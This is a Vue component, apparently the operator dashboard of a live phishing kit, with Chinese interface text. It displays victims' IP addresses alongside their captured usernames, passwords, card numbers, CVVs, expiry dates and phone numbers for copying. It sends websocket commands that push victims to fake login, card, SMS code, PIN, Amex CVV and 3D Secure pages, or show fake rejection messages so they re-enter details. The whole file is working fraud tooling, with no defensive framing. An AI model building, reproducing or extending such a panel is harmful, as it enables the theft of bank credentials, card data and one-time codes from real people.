<template>
  <div class="nx-monitor-v3 modern-compact-ui">
    <header class="monitor-header">
      <div class="header-left">
        <div class="brand">控制台 <span class="version">V3.0</span></div>
        <div class="stat-group">
          <div class="stat-item" :class="isWsConnected ? 'online' : 'offline'">
            <span class="dot"></span> {{ isWsConnected ? '实时连接中' : '连接已断开' }}
          </div>
          <div class="stat-item">
            <i class="el-icon-monitor"></i> 活跃终端: <span class="highlight">{{ onlineCount }}</span>
          </div>
        </div>
      </div>
      <div class="header-right">
        <el-button size="mini" type="danger" icon="el-icon-delete" @click="handleDeleteOfflineData">清理冗余</el-button>
        <el-divider direction="vertical"></el-divider>
        <i class="el-icon-refresh action-icon" @click="handleRefresh"></i>
        <i class="el-icon-full-screen action-icon" @click="toggleFullScreen"></i>
      </div>
    </header>

    <main class="monitor-body">
      <transition-group name="staggered-list" tag="div" class="user-grid">
        <div v-for="user in userList" :key="user.sessionId" class="compact-card list-complete-item">

          <div class="col-meta">
            <div class="meta-id">
              <span class="label">编号:</span>
              <span class="val">{{ user.sessionId.split('-')[1] || user.sessionId.slice(-4) }}</span>
            </div>
            <div class="meta-time">{{ user.relativeTime || '刚刚' }}前</div>
          </div>

          <div class="col-content">
            <div class="row-top">
              <div class="pill ip-pill">
                <i class="el-icon-location-information"></i> {{ user.userIp }}
              </div>

              <template v-for="(val, key) in getLatestBusinessData(user)">
                <div
                  class="pill business-pill clickable-copy"
                  :key="key"
                  @click="copyToClipboard(val, translateKey(key))"
                  title="点击复制内容"
                >
                  <span class="p-key">{{ translateKey(key) }}:</span>
                  <span class="p-val">{{ val }}</span>
                  <i class="el-icon-document-copy copy-hint"></i>
                </div>
              </template>

              <div v-if="Object.keys(getLatestBusinessData(user)).length === 0" class="pill empty-pill">
                等待交互数据...
              </div>
            </div>

            <div class="row-bottom">
              <span class="current-status-tag">
                <i class="el-icon-loading" v-if="user.currentStatus && user.currentStatus.includes('填写')"></i>
                状态: {{ user.currentStatus || '待机' }}
              </span>

              <span class="path-chain">
                <template v-for="(node, idx) in user.pageLink">
                  <el-popover
                    :key="idx"
                    placement="top"
                    width="300"
                    trigger="click"
                    popper-class="history-popover"
                  >
                    <div class="popover-content">
                      <div class="popover-title">{{ node.page }} - 数据详情</div>
                      <div v-for="(snap, sIdx) in node.dataList" :key="sIdx" class="pop-snap-item">
                        <div class="snap-time">记录时间: {{ formatTime(snap._updateTime) }}</div>
                        <div v-for="(v, k) in filterBusinessData(snap)" :key="k" class="snap-row" @click="copyToClipboard(v, k)">
                          <span class="k">{{ translateKey(k) }}:</span>
                          <span class="v">{{ v }}</span>
                        </div>
                      </div>
                      <div v-if="node.dataList.length === 0" class="empty-text">该页面暂无具体输入记录</div>
                    </div>
                    <span slot="reference" class="path-node" :class="{'is-last': idx === user.pageLink.length - 1}">
                      {{ node.page }}({{node.dataList.length}}条数据)
                    </span>
                  </el-popover>
                  <i v-if="idx < user.pageLink.length - 1" class="el-icon-arrow-right" :key="'arrow'+idx"></i>
                </template>
              </span>
            </div>
          </div>

          <div class="col-ops">
            <div class="operation-group">
              <el-dropdown trigger="click" @command="(cmd) => handleCommand(cmd, user)" class="margin-right-10">
                <el-button-group>
                  <el-button size="mini" type="primary" icon="el-icon-position">跳转控制</el-button>
                  <el-button size="mini" type="primary" class="dropdown-arrow-btn">
                    <i class="el-icon-arrow-down"></i>
                  </el-button>
                </el-button-group>
                <el-dropdown-menu slot="dropdown" class="monitor-dropdown">
                  <el-dropdown-item
                    v-for="opt in jumpOptions"
                    :key="opt.label"
                    :command="opt.command"
                    :divided="opt.divided"
                    :class="opt.customClass"
                  >
                    <i :class="opt.icon"></i> {{ opt.label }}
                  </el-dropdown-item>
                </el-dropdown-menu>
              </el-dropdown>

              <el-dropdown trigger="click" @command="(cmd) => handleCommand(cmd, user)">
                <el-button-group>
                  <el-button size="mini" type="warning" plain icon="el-icon-warning-outline">拒绝/错误</el-button>
                  <el-button size="mini" type="warning" plain class="dropdown-arrow-btn">
                    <i class="el-icon-arrow-down"></i>
                  </el-button>
                </el-button-group>
                <el-dropdown-menu slot="dropdown" class="monitor-dropdown danger-menu">
                  <el-dropdown-item
                    v-for="opt in rejectOptions"
                    :key="opt.label"
                    :command="opt.command"
                    :divided="opt.divided"
                    :class="opt.customClass"
                  >
                    <i :class="opt.icon"></i> {{ opt.label }}
                  </el-dropdown-item>
                </el-dropdown-menu>
              </el-dropdown>
            </div>

            <div class="icon-actions">
              <i class="el-icon-time icon-btn" @click="toggleDetails(user)" title="展开/收起完整历史"></i>
              <i class="el-icon-delete icon-btn disconnect" @click="confirmDisconnect(user)" title="断开连接"></i>
            </div>
          </div>

          <el-collapse-transition>
            <div v-if="user.showDetails" class="expanded-history-panel">
              <el-timeline size="small">
                <el-timeline-item v-for="(node, nIdx) in user.pageLink" :key="nIdx" :timestamp="formatTime(node.entryTime)">
                  <div class="node-detail">
                    <span class="node-page">{{ node.page }}</span>
                    <div class="snapshot-mini-list">
                      <div v-for="(snapshot, sIdx) in node.dataList" :key="sIdx" class="mini-snapshot" v-if="hasRealData(snapshot)">
                        <span class="snap-time">[{{ formatTime(snapshot._updateTime) }}]</span>
                        <span v-for="(v, k) in filterBusinessData(snapshot)" :key="k" class="snap-kv" @click="copyToClipboard(v, k)">
                          {{ translateKey(k) }}: {{ v }}
                        </span>
                      </div>
                    </div>
                  </div>
                </el-timeline-item>
              </el-timeline>
            </div>
          </el-collapse-transition>
        </div>
      </transition-group>

      <el-empty v-if="userList.length === 0" description="等待终端接入..." :image-size="120"></el-empty>
    </main>

    <el-dialog title="远程URL指派" :visible.sync="redirectDialogVisible" width="380px">
      <el-form label-position="top">
        <el-form-item label="请输入目标页面路径">
          <el-input v-model="redirectUrl" placeholder="/login_auth.html" clearable>
            <template slot="prepend">URL</template>
          </el-input>
        </el-form-item>
      </el-form>
      <div slot="footer">
        <el-button size="small" @click="redirectDialogVisible = false">取消</el-button>
        <el-button size="small" type="primary" @click="executeRedirect">确认跳转</el-button>
      </div>
    </el-dialog>
  </div>
</template>

<script>
import SockJS from 'sockjs-client';
import Stomp from 'stompjs';

export default {
  name: 'TrackerMonitorV3',
  data() {
    return {
      userList: [],
      isWsConnected: false,
      stompClient: null,
      onlineCount: 0,
      redirectDialogVisible: false,
      redirectUrl: '',
      activeUser: null,
      timer: null,
      jumpOptions: [
        { label: '登录页', command: 'to_login', icon: 'el-icon-user' },
        { label: '账单页/信息页', command: 'to_billing', icon: 'el-icon-bank-card' },
        { label: '填卡页', command: 'to_card', icon: 'el-icon-edit-outline' },
        { label: '验证码验证', command: 'to_sms', icon: 'el-icon-message' },
        { label: '登录验证码验证', command: 'to_login_sms', icon: 'el-icon-mobile-phone' },
        { label: 'APP验证', command: 'to_app', icon: 'el-icon-set-up' },
        { label: 'PING验证', command: 'to_pin', icon: 'el-icon-cpu' },
        { label: '运通CVV验证', command: 'to_amex', icon: 'el-icon-key' },
        { label: '拨号验证', command: 'to_call', icon: 'el-icon-phone-outline' },
        { label: '3D Secure验证', command: 'to_3d', icon: 'el-icon-lock' },
        { label: '解除使用限制页', command: 'to_unlock', icon: 'el-icon-unlock' },
        { label: '跳转完成', command: 'to_success', icon: 'el-icon-circle-check', customClass: 'text-success' },
        { label: '手动输入URL', command: 'Redirect', icon: 'el-icon-link', divided: true }
      ],
      rejectOptions: [
        { label: '账号密码错误', command: 'err_login', icon: 'el-icon-circle-close' },
        { label: '拒绝卡号', command: 'err_card', icon: 'el-icon-warning' },
        { label: '验证码错误', command: 'err_sms', icon: 'el-icon-chat-dot-square' },
        { label: '登录验证码错误', command: 'err_login_sms', icon: 'el-icon-error', divided: true },
        { label: 'APP认证失败', command: 'err_app', icon: 'el-icon-remove-outline' },
        { label: 'PIN码错误', command: 'err_pin', icon: 'el-icon-monitor' },
        { label: '运通AMEX码错误', command: 'err_amex', icon: 'el-icon-key' },
        { label: '拨号认证错误', command: 'err_call', icon: 'el-icon-phone' },
        { label: '3D Secure验证错误', command: 'err_3d', icon: 'el-icon-circle-close' },
        { label: '解除使用限制错误', command: 'err_unlock', icon: 'el-icon-warning-outline' },
        { label: '强制切断连接', command: 'disconnect', icon: 'el-icon-switch-button', customClass: 'text-danger', divided: true }
      ]
    };
  },
  created() {
    this.initWebSocket();
    this.startTimeTick();
  },
  beforeDestroy() {
    if (this.timer) clearInterval(this.timer);
  },
  methods: {
    startTimeTick() {
      this.timer = setInterval(() => {
        const now = new Date().getTime();
        this.userList.forEach(user => {
          if (!user.updateTime) return;
          const diff = Math.floor((now - new Date(user.updateTime).getTime()) / 1000);
          let display = '';
          if (diff < 60) display = diff + '秒';
          else if (diff < 3600) display = Math.floor(diff / 60) + '分钟';
          else if (diff < 86400) display = Math.floor(diff / 3600) + '小时';
          else display = Math.floor(diff / 86400) + '天';
          this.$set(user, 'relativeTime', display);
        });
      }, 1000);
    },
    copyToClipboard(text, label) {
      if (!text) return;
      const input = document.createElement('textarea');
      input.value = text;
      document.body.appendChild(input);
      input.select();
      document.execCommand('copy');
      document.body.removeChild(input);
      this.$message({ message: `${label} 已成功复制到剪贴板`, type: 'success', duration: 1500 });
    },
    initWebSocket() {
      const adminId = 'ADM-' + Math.random().toString(36).substr(2, 4).toUpperCase();
      const socketUrl = 'http://localhost:8080/ws/tracker?session-id=' + adminId;
      const socket = new SockJS(socketUrl);
      this.stompClient = Stomp.over(socket);
      this.stompClient.debug = null;
      this.stompClient.connect({ 'session-id': adminId }, () => {
        this.isWsConnected = true;
        this.stompClient.subscribe('/topic/updates', (msg) => this.updateUserList(JSON.parse(msg.body)));
        this.stompClient.subscribe('/topic/online_stats', (msg) => {
          this.onlineCount = JSON.parse(msg.body).frontOnline || 0;
        });
        this.stompClient.send("/app/request_history", {}, "{}");
        this.stompClient.send("/app/request_online_stats", {}, "{}");
      }, () => {
        this.isWsConnected = false;
        setTimeout(this.initWebSocket, 5000);
      });
    },
    updateUserList(data) {
      const sid = data.sessionId || data.session_id;
      if (data.event === 'Offline') {
        this.userList = this.userList.filter(u => u.sessionId !== sid);
        return;
      }
      const index = this.userList.findIndex(u => u.sessionId === sid);
      const showDetails = index > -1 ? this.userList[index].showDetails : false;
      const updatedUser = { ...JSON.parse(JSON.stringify(data)), sessionId: sid, showDetails };
      if (index > -1) this.userList.splice(index, 1, updatedUser);
      else this.userList.unshift(updatedUser);
    },
    getLatestBusinessData(user) {
      const result = {};
      if (user.businessPreview) return user.businessPreview;
      if (!user.pageLink) return result;
      [...user.pageLink].reverse().forEach(node => {
        if (node.dataList) {
          [...node.dataList].reverse().forEach(snap => {
            Object.keys(snap).forEach(key => {
              if (!key.startsWith('_') && !result[key] && snap[key]) result[key] = snap[key];
            });
          });
        }
      });
      return result;
    },
    translateKey(key) {
      const maps = { 'username': '用户名', 'password': '密码', 'card_number': '卡号', 'cvv': 'CVV', 'expiry_date': '有效期', 'phone': '手机' };
      return maps[key] || key;
    },
    toggleDetails(user) {
      user.showDetails = !user.showDetails;
      this.$forceUpdate();
    },
    handleCommand(cmd, user) {
      if (cmd === 'Redirect') {
        this.$prompt('请输入跳转目标 URL', '手动跳转', { confirmButtonText: '执行跳转', cancelButtonText: '取消' }).then(({ value }) => {
          this.sendRemoteCommand(user.sessionId, 'Redirect', value);
        });
      } else if (cmd === 'disconnect') {
        this.$confirm('确定切断该会话连接吗?', '警告', { type: 'error' }).then(() => {
          this.stompClient.send("/app/disconnect",{}, user.sessionId);
        });
      } else {
        this.sendRemoteCommand(user.sessionId, cmd);
      }
    },
    sendRemoteCommand(sessionId, command, value = null) {
      if (!this.stompClient) return;
      this.stompClient.send("/app/send_command", {}, JSON.stringify({ session_id: sessionId, command: command, target_url: value }));
      this.$message.success(`指令 [${command}] 已下发`);
    },
    executeRedirect() {
      this.stompClient.send("/app/send_command", { }, JSON.stringify({ command: 'Redirect', session_id: this.activeUser.sessionId, target_url: this.redirectUrl }));
      this.redirectDialogVisible = false;
      this.$message.success('指令已送达终端');
    },
    filterBusinessData(snapshot) {
      const filtered = {};
      Object.keys(snapshot).forEach(key => { if (!key.startsWith('_')) filtered[key] = snapshot[key]; });
      return filtered;
    },
    hasRealData(snapshot) {
      return Object.keys(snapshot).some(key => !key.startsWith('_'));
    },
    formatTime(timeStr) {
      if (!timeStr) return '--:--';
      const date = new Date(timeStr);
      return date.toTimeString().split(' ')[0];
    },
    handleDeleteOfflineData() {
      this.stompClient.send("/app/delete_offline", {}, "{}");
      this.$message.warning('正在清理全服缓存...');
    },
    handleRefresh() { location.reload(); },
    toggleFullScreen() {
      if (!document.fullscreenElement) document.documentElement.requestFullscreen();
      else document.exitFullscreen();
    },
    confirmDisconnect(user) {
      this.$confirm('确定强制切断此连接？用户端将停止所有追踪。', '安全警告', { type: 'error' }).then(() => {
        this.stompClient.send("/app/disconnect", {}, user.sessionId);
      });
    }
  }
};
</script>

<style lang="scss" scoped>
.nx-monitor-v3 {
  background: #f0f2f5;
  min-height: 100vh;

  .monitor-header {
    background: #fff; height: 50px; display: flex; justify-content: space-between; align-items: center;
    padding: 0 20px; box-shadow: 0 1px 4px rgba(0,0,0,0.1); position: sticky; top: 0; z-index: 100;
    .header-left {
      display: flex; align-items: center; gap: 30px;
      .brand { font-weight: bold; color: #333; .version { font-size: 10px; background: #eee; padding: 2px 5px; border-radius: 4px; } }
      .stat-group {
        display: flex; gap: 15px; font-size: 12px;
        .dot { width: 8px; height: 8px; border-radius: 50%; background: #ff4d4f; display: inline-block; margin-right: 5px; }
        .online .dot { background: #52c41a; box-shadow: 0 0 5px #52c41a; }
        .highlight { font-weight: bold; color: #1890ff; }
      }
    }
    .action-icon { margin-left: 15px; cursor: pointer; color: #999; &:hover { color: #1890ff; } }
  }

  .monitor-body { padding: 15px; .user-grid { display: flex; flex-direction: column; gap: 8px; } }

  .compact-card {
    background: #fff; border: 1px solid #e8e8e8; border-radius: 4px;
    display: flex; flex-wrap: wrap; padding: 10px 15px; align-items: center; transition: all 0.2s;
    &:hover { border-color: #1890ff; box-shadow: 0 4px 12px rgba(0,0,0,0.05); }

    .col-meta {
      width: 120px; border-right: 1px solid #f0f0f0;
      .meta-id { font-size: 13px; color: #999; .val { font-weight: bold; color: #333; margin-left: 4px; } }
      .meta-time { font-size: 11px; color: #1890ff; margin-top: 5px; font-weight: 500; }
    }

    .col-content {
      flex: 1; padding: 0 20px; display: flex; flex-direction: column; gap: 8px;

      .row-top {
        display: flex; flex-wrap: wrap; gap: 8px;
        .pill {
          padding: 2px 10px; font-size: 12px; border-radius: 2px; background: #f5f5f5; color: #8c8c8c; border: 1px solid #d9d9d9;
          &.ip-pill { color: #1890ff; border-color: #91d5ff; background: #e6f7ff; }
          &.business-pill {
            background: #fff; border-style: dashed; cursor: pointer; transition: all 0.2s;
            .p-key { color: #999; margin-right: 4px; }
            .p-val { font-weight: bold; color: #333; }
            .copy-hint { margin-left: 5px; font-size: 10px; color: #bfbfbf; opacity: 0; }
            &:hover {
              border-color: #1890ff; color: #1890ff;
              .copy-hint { opacity: 1; }
            }
          }
        }
      }

      .row-bottom {
        display: flex; align-items: center; gap: 12px; font-size: 12px;
        .current-status-tag { color: #fa8c16; background: #fff7e6; padding: 1px 6px; border-radius: 2px; }
        .path-chain {
          color: #bfbfbf; display: flex; align-items: center; gap: 5px;
          .path-node {
            cursor: pointer; color: #8c8c8c; padding: 0 4px; border-radius: 2px;
            &:hover { color: #1890ff; background: #e6f7ff; }
            &.is-last { color: #333; font-weight: bold; }
          }
          i { font-size: 10px; }
        }
      }
    }

    .col-ops {
      display: flex; align-items: center; gap: 10px;
      .btn-group-item { padding: 7px 15px; }
      .icon-actions {
        display: flex; gap: 12px; margin-left: 10px; border-left: 1px solid #f0f0f0; padding-left: 15px;
        .icon-btn {
          font-size: 16px; color: #bfbfbf; cursor: pointer;
          &:hover { color: #1890ff; }
          &.disconnect:hover { color: #ff4d4f; }
        }
      }
    }

    .expanded-history-panel {
      width: 100%; margin-top: 15px; padding-top: 15px; border-top: 1px solid #f0f0f0; background: #fafafa; padding: 10px;
      .node-page { font-weight: bold; color: #1890ff; font-size: 13px; }
      .snapshot-mini-list {
        margin-top: 8px;
        .mini-snapshot {
          font-size: 12px; margin-bottom: 5px; color: #666;
          .snap-time { color: #bbb; margin-right: 8px; }
          .snap-kv {
            background: #eee; padding: 2px 6px; border-radius: 2px; margin-right: 5px; cursor: copy;
            &:hover { background: #1890ff; color: #fff; }
          }
        }
      }
    }
  }
}

.history-popover {
  padding: 0 !important;
  .popover-content {
    .popover-title { background: #1890ff; color: #fff; padding: 8px 12px; font-weight: bold; font-size: 13px; }
    .pop-snap-item {
      padding: 10px; border-bottom: 1px solid #f0f0f0;
      &:last-child { border-bottom: none; }
      .snap-time { font-size: 11px; color: #999; margin-bottom: 5px; }
      .snap-row {
        font-size: 12px; margin-bottom: 3px; cursor: pointer;
        .k { color: #666; margin-right: 5px; }
        .v { color: #333; font-weight: 500; }
        &:hover .v { color: #1890ff; text-decoration: underline; }
      }
    }
    .empty-text { padding: 20px; text-align: center; color: #ccc; font-size: 12px; }
  }
}

/* 🚨 下拉框核心优化样式 🚨 */
.operation-group {
  display: flex;
  align-items: center;

  .margin-right-10 { margin-right: 10px; }

  .el-button-group {
    display: flex;
    .el-button--mini { padding: 7px 12px; height: 28px; }
    .dropdown-arrow-btn { padding: 7px 4px; margin-left: -1px; width: 22px; }
  }
}

/* 全局覆盖 monitor-dropdown 样式，解决 divided 错位和图标对齐 */
.el-dropdown-menu.monitor-dropdown {
  margin-top: 5px !important;
  padding: 5px 0;
  border: 1px solid #ebeef5;
  box-shadow: 0 2px 12px 0 rgba(0,0,0,.1);

  .el-dropdown-menu__item {
    font-size: 12px;
    padding: 0 16px;
    line-height: 32px; // 统一行高
    display: flex;
    align-items: center;
    color: #606266;

    i {
      margin-right: 8px;
      font-size: 14px;
      width: 14px;
      text-align: center;
      vertical-align: middle;
      position: relative;
      top: -1px; // 图标微调居中
    }

    /* 修复 divided 属性引起的错位 */
    &.el-dropdown-menu__item--divided {
      margin-top: 6px;
      border-top: 1px solid #ebeef5;

      &:before {
        display: none; // 禁用 elementUI 默认的伪类分割线，改用 border-top 更稳健
      }
    }

    &.text-success { color: #67C23A !important; i { color: #67C23A; } }
    &.text-danger { color: #F56C6C !important; i { color: #F56C6C; } }

    &:not(.is-disabled):hover {
      background-color: #ecf5ff;
      color: #66b1ff;
    }
  }
}

.staggered-list-enter-active, .staggered-list-leave-active { transition: all 0.5s; }
.staggered-list-enter, .staggered-list-leave-to { opacity: 0; transform: translateX(-30px); }
</style>
